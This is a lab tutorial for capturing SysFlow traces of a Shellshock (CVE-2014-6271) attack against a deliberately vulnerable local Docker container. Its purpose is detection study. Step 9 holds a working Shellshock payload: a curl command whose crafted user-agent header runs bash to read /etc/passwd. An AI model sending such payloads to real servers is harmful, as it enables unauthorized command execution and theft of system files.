**Attack Background:** Shellshock, also known as Bashdoor, represents a group of security vulnerabilities within the extensively utilized Unix Bash shell. The inaugural instance of this vulnerability was revealed on September 24, 2014. Numerous internet-exposed services, including certain web server setups such as Apache, rely on Bash for handling specific requests, thereby enabling potential attackers to exploit vulnerable iterations of Bash for executing arbitrary commands. Such exploitation could lead to unauthorized access to a computer system.

**Attack Overview:** We will utilize the Sysflow Notebook and the Sysflow collector to identify the attack on our machine and collect traces so we can create graphlets to visualize how these attacks really happen. 

**Instructions:**

1. First open four terminal windows.
2. Now in one of those windows, you will first make sure you have the directory you want to mount the Sysflow Notebook and Sysflow collector. To create that directory, you will do `mkdir -p /directory/folder`, for this example, we will use the /data/rcos directory so the command we will run will be `mkdir -p /data/rcos`. 
3. Since now that we have the directory we will mount everything to, paste the following command on your command line to run the Sysflow Notebook and press enter.

`#!/bin/bash
sudo docker run --rm -d --name sfnb \
    -e NB_USER=jovyan \
    --user root \
    -e CHOWN_HOME=yes \
    -e NB_UID=$(id -u) \
    -e NB_GID=$(id -g) \
    -e CHOWN_HOME_OPTS='-R' \
    -w /home/jovyan/ \
    -v $(pwd)/pynb:/home/jovyan/work \
    -v /data/rcos:/home/jovyan/work/data/rcos\
    -p 8888:8888 \
    ghcr.io/sysflow-telemetry/sfnb:0.5.1`
<be>

**NOTE: **Where **/data/rcos** is located in the above command, that should be where you put the directory that we created in step 2. 

4. After you run this command you should get something that looks like this:
![image](https://github.com/WangWNico/sf-lab/assets/156352293/be085680-7591-47bf-a505-d9fadc73deba)

5. To make sure our Sysflow notebook is running successfully, we need to type in the following command in our command line:
`sudo docker logs sfnb` 
This will give us a page that looks like:
![image](https://github.com/WangWNico/sf-lab/assets/156352293/82c3dc42-b11c-4a52-8feb-b272ca286dc7)
Now where it says "To access the server, open this file in a browser:" at the bottom of the screen, you notice you will see that there are 3 links. If you click on any of those links, you will see that you'll be able to get into the Jupyter Notebook and see your directory there. This will be where you can see your traces and create data visualizations for those traces.

6. Now go to another new terminal window and go to this website: https://hub.docker.com/r/vulnerables/cve-2014-6271. This is where you will find the attack itself and some of the commands we will be using in this demo.

7. After visiting the website, we will get the first command they provide, which is to run the environment for the attack. We will edit the following command `docker run --rm -it -p 8080:80 vulnerables/cve-2014-6271` by including a `-d` to allow the environment for the attack to run on the background and a `--name=attack` to give this container the name attack, to make it easier for Sysflow to monitor this container. The new command should be: `docker run --rm -it -d --name=attack -p 8080:80 vulnerables/cve-2014-6271` Copy and paste this command into your command line and press enter.
You should see something like this: 
![image](https://github.com/WangWNico/sf-lab/assets/156352293/b3835c9a-c296-4b2a-b57f-4f08f01b670a)
You can run the command `sudo docker ps` to see if your container is running.

8. Now we will run the Sysflow collector and modify the filter tag `-e FILTER="" \` and add `-e FILTER="container.name=attack" \` to force Sysflow into only monitoring the "attack" container. Also, we will modify the `-e INTERVAL=60 \` tag to `-e INTERVAL=360 \` to get traces every 360 seconds and not 60 (this is a preference thing, you can do whatever interval you'd like). After doing that run the Sysflow collector command below:

`DIR=$( cd -- "$( dirname -- "${BASH_SOURCE[0]}" )" &> /dev/null && pwd )
 sudo docker run \
    --privileged \
    --name=collector \
    -v /var/run/docker.sock:/host/var/run/docker.sock \
    -v /dev:/host/dev \
    -v /proc:/host/proc:ro \
    -v /boot:/host/boot:ro \
    -v /lib/modules:/host/lib/modules:ro \
    -v /usr:/host/usr:ro \
    -v /etc/:/host/etc:ro \
    -v /var/lib:/host/var/lib:ro \
    -v /data/rcos:/data \
    -e EXPORTER_ID=${HOSTNAME} \
    -e OUTPUT=/data/ \
    -e INTERVAL=360 \
    -e FALCO_BPF_PROBE="" \
    -e FILTER="container.name=attack" \
    --rm sysflowtelemetry/sf-collector:0.6.0`

**NOTE:** Make sure that wherever you see **/data/rcos** or **/data**, you need to modify with the name of the directory we created in step 2, which in this case is `/data/rcos`.
To know that Sysflow is running successfully, you should see this screen.
![image](https://github.com/WangWNico/sf-lab/assets/156352293/cdd96950-6564-4ffc-a29f-96d4e3fcb6ae)

9. Now go into another new terminal window and run the rest of the attack. Go to your command line and copy and paste this command `curl -H "user-agent: () { :; }; echo; echo; /bin/bash -c 'cat /etc/passwd'" \ http://localhost:8080/cgi-bin/vulnerable ` to successfully run the attack on your machine. You should see this page after running the attack:
![image](https://github.com/WangWNico/sf-lab/assets/156352293/fb335d06-1eae-43b9-b7be-feb3c82810a7)

10. Since the attack has been done, you can go into the Sysflow collector page and press the commands `CTRL + C` to stop Sysflow from monitoring the attack container.

11. Finally, if you go into the Sysflow Jupyter notebook, you should have some Sysflow traces in your folder which is in the left of the picture below, in this case since the directory we mounted everything to is `/data/rcos`, the traces are in the`rcos` folder. 
![image](https://github.com/WangWNico/sf-lab/assets/156352293/d5151e79-1875-4f97-b429-d3e53f95c464)
